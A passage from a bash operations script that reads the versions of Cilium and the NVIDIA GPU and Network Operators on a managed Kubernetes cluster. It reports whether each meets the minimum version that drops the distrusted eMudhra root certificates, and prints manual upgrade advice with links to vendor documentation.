        set_image "$name" "$ns" "$deploy" "$container" "$LB_IMAGE_REPO:$LB_FIXED@sha256:$lb_digest" "$label"
      fi
    fi
    fi
    fi
  fi
  fi
fi

# ----- cilium (advisory only: never upgraded by this script) -----
# Cilium is the CNI — a core add-on. Per the add-on lifecycle FAQ: Crusoe
# manages installation and critical upgrades; routine version upgrades are
# the customer's. The release is a standard helm release (the upstream
# chart), not control-plane-pinned. This script never upgrades it — it
# reports the running version against the fixed minimum so the customer
# knows whether the upgrade still needs doing.
if wanted cilium && [[ "$MODE" != rollback ]]; then
  # the advisories are SKIPPED in rollback mode (found by review,
  # 2026-11-24: a --rollback run printed them under "after applying"
  # and counted them as advised — the script had just REMOVED the fix,
  # so the output told the operator to do the very things the rollback
  # undid; the helm and image sections already report rollback SKIPs)
  name=cilium
  # three states must not collapse into "not installed" (found by
  # review, 2026-11-24: a failed probe — RBAC, API blip — and an
  # unparseable image reference both read as absent, and skip_absent is
  # DEBUG-tier, so an exposed add-on went unchecked with exit 0)
  cilium_raw=""; cilium_ver=""
  cilium_skip=no
  if cilium_raw=$(kc -n kube-system get ds cilium -o jsonpath='{.spec.template.spec.containers[?(@.name=="cilium-agent")].image}' 2>"$tmp/err"); then
    cilium_ver=$(printf '%s' "$cilium_raw" | sed -n 's/.*cilium:v\([0-9.]*\).*/\1/p')
    if [[ -n "$cilium_raw" && -z "$cilium_ver" ]]; then
      result "$BAD" "$name" "installed but its version cannot be read from the image reference: $cilium_raw. Inspect the DaemonSet with the kubectl command above; routine version upgrades are yours to perform per the add-on lifecycle FAQ (https://support.crusoecloud.com/hc/en-us/articles/51219137692571-FAQ-CMK-Add-on-Lifecycle-and-Upgrades), following https://docs.cilium.io/en/stable/operations/upgrade/"; failures=$((failures+1)); cilium_skip=yes
    fi
  elif grep -q "NotFound" "$tmp/err" 2>/dev/null; then
    :  # genuinely absent — the skip_absent below reports it
  else
    result "$BAD" "$name" "cannot read the cilium DaemonSet, so it was not checked: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"; failures=$((failures+1)); cilium_skip=yes
  fi
  if [[ $cilium_skip == yes ]]; then
    :
  elif [[ -z "$cilium_ver" ]]; then
    skip_absent "$SKIP" "$name" "not installed (no DaemonSet kube-system/cilium)"
  elif ver_ge "$cilium_ver" "1.19.10"; then
    result "$OK" "$name" "on $cilium_ver, which has the fix (>= 1.19.10)"; skipped=$((skipped+1))
  elif [[ "$cilium_ver" == 1.19.6 || "$cilium_ver" == 1.19.6.* ]]; then
    warn_result "$WARN" "$name" "on $cilium_ver (the GB/AMD cap): the eMudhra roots are removed by the host-bundle procedure, not by this script. Manual action needed: coordinate the host-bundle procedure with Crusoe Support — a critical upgrade is coordinated with you per the add-on lifecycle FAQ (https://support.crusoecloud.com/hc/en-us/articles/51219137692571-FAQ-CMK-Add-on-Lifecycle-and-Upgrades)"
    manual "cilium: on $cilium_ver (GB/AMD cap) — coordinate the host-bundle procedure with whoever manages the cluster (https://docs.crusoe.ai/orchestration/cmk/shared-responsibility)"
  else
    warn_result "$WARN" "$name" "on $cilium_ver, older than 1.19.10, the minimum version with the fix. Manual action needed: routine version upgrades are yours to perform; a critical upgrade is coordinated with you by Crusoe Support (the add-on lifecycle FAQ: https://support.crusoecloud.com/hc/en-us/articles/51219137692571-FAQ-CMK-Add-on-Lifecycle-and-Upgrades). This is the CNI: plan a maintenance window — in-flight connections reset while pods restart — and follow the upstream upgrade guide (one minor release at a time: https://docs.cilium.io/en/stable/operations/upgrade/)"
    manual "cilium: upgrade from $cilium_ver to >= 1.19.10 — maintenance window required (the CNI restarts reset in-flight connections); routine upgrades are yours per the add-on lifecycle FAQ (https://support.crusoecloud.com/hc/en-us/articles/51219137692571-FAQ-CMK-Add-on-Lifecycle-and-Upgrades), following https://docs.cilium.io/en/stable/operations/upgrade/ (one minor at a time); on GB/AMD clusters use the 1.19.6 host-bundle procedure instead"
  fi
fi

# ----- nvidia operators (advisory only: never upgraded by this script) -----
# Both operators are third-party and operator-managed: the operator itself
# re-renders its DaemonSets on reconcile, so an in-place patch or a helm
# change made here would be reverted. The fixed versions exist upstream
# (verified clean 2026-11-20: GPU Operator v26.7.3 built with go1.26.11,
# Network Operator v26.10.0 built with go1.27.4); upgrading the operator
# is the add-on owner's / platform's action. This script reports the
# running version against the fixed one so the customer knows whether
# the upgrade is still needed.
if wanted nvidia-gpu-operator && [[ "$MODE" != rollback ]]; then
  # advisories are skipped in rollback mode (see the cilium block above)
  name=nvidia-gpu-operator
  # three states must not collapse into "not installed" (found by
  # review, 2026-11-24: same rule as cilium — a failed probe and an
  # unparseable image reference both read as absent, DEBUG-tier, exit 0)
  gop_raw=""; gop_ver=""; gop_skip=no
  if gop_raw=$(kc -n nvidia-gpu-operator get deployment gpu-operator -o jsonpath='{.spec.template.spec.containers[?(@.name=="gpu-operator")].image}' 2>"$tmp/err"); then
    gop_ver=$(printf '%s' "$gop_raw" | sed -n 's/.*gpu-operator:v\([0-9.]*\).*/\1/p')
    if [[ -n "$gop_raw" && -z "$gop_ver" ]]; then
      result "$BAD" "$name" "installed but its version cannot be read from the image reference: $gop_raw. Inspect the Deployment with the kubectl command above; the GPU Operator manages its own upgrades — see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"; failures=$((failures+1)); gop_skip=yes
    fi
  elif grep -q "NotFound" "$tmp/err" 2>/dev/null; then
    :  # genuinely absent
  else
    result "$BAD" "$name" "cannot read the gpu-operator Deployment, so it was not checked: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"; failures=$((failures+1)); gop_skip=yes
  fi
  if [[ ${gop_skip:-no} == yes ]]; then
    :
  elif [[ -z "$gop_ver" ]]; then
    skip_absent "$SKIP" "$name" "not installed (no Deployment nvidia-gpu-operator/gpu-operator)"
  elif ver_ge "$gop_ver" "26.7.3"; then
    result "$OK" "$name" "on v$gop_ver, which has the fix (>= v26.7.3)"; skipped=$((skipped+1))
  else
    warn_result "$WARN" "$name" "on v$gop_ver, older than v26.7.3, the first version built with Go 1.26.10+ (its image bundle carries the distrusted eMudhra roots). Manual action needed: upgrade the GPU Operator to v26.7.3 or later — the operator manages its own DaemonSets, so this script cannot patch or upgrade it; see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"
    manual "nvidia-gpu-operator: upgrade from v$gop_ver to >= v26.7.3 (first Go 1.26.10+ build); the operator manages its DaemonSets — coordinate with the add-on owner"
  fi
fi

if wanted nvidia-network-operator && [[ "$MODE" != rollback ]]; then
  # advisories are skipped in rollback mode (see the cilium block above)
  name=nvidia-network-operator
  nop_raw=""; nop_ver=""; nop_skip=no
  if nop_raw=$(kc -n nvidia-network-operator get deployment network-operator -o jsonpath='{.spec.template.spec.containers[?(@.name=="network-operator")].image}' 2>"$tmp/err"); then
    nop_ver=$(printf '%s' "$nop_raw" | sed -n 's/.*network-operator:v\([0-9.]*\).*/\1/p')
    if [[ -n "$nop_raw" && -z "$nop_ver" ]]; then
      result "$BAD" "$name" "installed but its version cannot be read from the image reference: $nop_raw. Inspect the Deployment with the kubectl command above; the Network Operator manages its own upgrades — see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"; failures=$((failures+1)); nop_skip=yes
    fi
  elif grep -q "NotFound" "$tmp/err" 2>/dev/null; then
    :  # genuinely absent
  else
    result "$BAD" "$name" "cannot read the network-operator Deployment, so it was not checked: $(tr -d '\n' < "$tmp/err"). Re-run this script; if it persists, check the error above and your cluster access"; failures=$((failures+1)); nop_skip=yes
  fi
  if [[ ${nop_skip:-no} == yes ]]; then
    :
  elif [[ -z "$nop_ver" ]]; then
    skip_absent "$SKIP" "$name" "not installed (no Deployment nvidia-network-operator/network-operator)"
  elif ver_ge "$nop_ver" "26.10.0"; then
    result "$OK" "$name" "on v$nop_ver, which has the fix (>= v26.10.0)"; skipped=$((skipped+1))
  else
    warn_result "$WARN" "$name" "on v$nop_ver, older than v26.10.0, the first version built with Go 1.26.10+ (its image bundle carries the distrusted eMudhra roots). Manual action needed: upgrade the Network Operator to v26.10.0 or later — the operator manages its own DaemonSets, so this script cannot patch or upgrade it; see the add-on docs (https://docs.crusoe.ai/orchestration/cmk/cmk-addons/#supported-add-ons)"
    manual "nvidia-network-operator: upgrade from v$nop_ver to >= v26.10.0 (first Go 1.26.10+ build); the operator manages its DaemonSets — coordinate with the add-on owner"
  fi
fi

echo
if [[ ${#MANUAL[@]} -gt 0 ]]; then
  [[ "$MODE" == apply ]] && echo "Manual action needed:" || echo "Manual action that will be needed after applying:"
  for m in "${MANUAL[@]}"; do printf '  - %s\n' "$m"; done
  echo
fi
changed="changed"; [[ "$MODE" == dry-run ]] && changed="would change"
echo "Summary: $applied $changed, $skipped skipped, $na n/a, $advised advised, $failures failed"
(( failures == 0 ))
